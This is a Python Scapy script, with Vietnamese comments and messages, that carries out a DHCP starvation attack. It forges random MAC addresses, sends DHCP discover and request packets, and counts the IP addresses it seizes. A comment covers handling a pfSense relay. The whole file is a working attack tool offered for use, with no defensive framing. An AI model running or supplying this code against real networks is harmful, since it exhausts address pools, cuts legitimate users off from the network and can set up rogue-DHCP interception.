#!/usr/bin/env python3
from scapy.all import *
import random
import time

IFACE = "eth0"
COUNT = 30

WAIT_OFFER = 0.5
WAIT_ACK = 0.5
DELAY_BETWEEN = 0.05


def random_mac():
    return "02:00:00:%02x:%02x:%02x" % (
        random.randint(0, 255), random.randint(0, 255), random.randint(0, 255)
    )


def get_message_type(pkt):
    if not pkt.haslayer(DHCP):
        return None
    for opt in pkt[DHCP].options:
        if isinstance(opt, tuple) and opt[0] == "message-type":
            return opt[1]
    return None


def get_server_id(pkt):
    """QUAN TRỌNG: lấy Server Identifier từ DHCP option, KHÔNG lấy từ IP header,
       vì IP header đã bị relay pfSense ghi đè lại thành IP của relay."""
    if not pkt.haslayer(DHCP):
        return None
    for opt in pkt[DHCP].options:
        if isinstance(opt, tuple) and opt[0] == "server_id":
            return opt[1]
    return None


def run_attack():
    conf.checkIPaddr = False
    success = 0
    nak_count = 0
    no_offer_count = 0

    print(f"[*] Bắt đầu DHCP Starvation qua interface '{IFACE}', số lượng: {COUNT}\n")

    for i in range(1, COUNT + 1):
        mac = random_mac()
        xid = random.randint(1, 999999)
        mac_bytes = bytes.fromhex(mac.replace(":", ""))

        captured = []

        def process(pkt):
            if pkt.haslayer(BOOTP) and pkt[BOOTP].xid == xid:
                captured.append(pkt)

        sniffer = AsyncSniffer(iface=IFACE, filter="udp and (port 67 or port 68)",
                                prn=process, store=False)
        sniffer.start()
        time.sleep(0.2)

        discover = (
            Ether(dst="ff:ff:ff:ff:ff:ff", src=mac) /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67) /
            BOOTP(chaddr=mac_bytes, xid=xid, flags=0x8000) /
            DHCP(options=[("message-type", "discover"), "end"])
        )
        sendp(discover, iface=IFACE, verbose=0)
        time.sleep(WAIT_OFFER)

        offered_ip = None
        real_server_id = None
        for pkt in captured:
            if get_message_type(pkt) == 2:  # OFFER
                offered_ip = pkt[BOOTP].yiaddr
                real_server_id = get_server_id(pkt)   # <-- lấy đúng chỗ này
                break

        if not offered_ip or not real_server_id:
            print(f"[-] #{i} MAC {mac} -> Không nhận được OFFER hợp lệ")
            no_offer_count += 1
            sniffer.stop()
            time.sleep(DELAY_BETWEEN)
            continue

        captured.clear()
        request = (
            Ether(dst="ff:ff:ff:ff:ff:ff", src=mac) /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67) /
            BOOTP(chaddr=mac_bytes, xid=xid, flags=0x8000) /
            DHCP(options=[
                ("message-type", "request"),
                ("requested_addr", offered_ip),
                ("server_id", real_server_id),   # <-- dùng giá trị đúng, VD 192.168.0.100
                "end"
            ])
        )
        sendp(request, iface=IFACE, verbose=0)
        time.sleep(WAIT_ACK)

        result_type = None
        for pkt in captured:
            mtype = get_message_type(pkt)
            if mtype in (5, 6):
                result_type = mtype
                break

        sniffer.stop()

        if result_type == 5:
            success += 1
            print(f"[+] #{i} MAC {mac} -> Chiếm thành công IP {offered_ip} (ACK)")
        elif result_type == 6:
            nak_count += 1
            print(f"[x] #{i} MAC {mac} -> Bị từ chối IP {offered_ip} (NAK)")
        else:
            print(f"[!] #{i} MAC {mac} -> Offer {offered_ip} nhưng không thấy ACK/NAK")

        time.sleep(DELAY_BETWEEN)

    print(f"\n===== KẾT QUẢ =====")
    print(f"Tổng số vòng chạy     : {COUNT}")
    print(f"Chiếm IP thành công   : {success}")
    print(f"Bị NAK (từ chối)      : {nak_count}")
    print(f"Không nhận được OFFER : {no_offer_count}")


if __name__ == "__main__":
    run_attack()
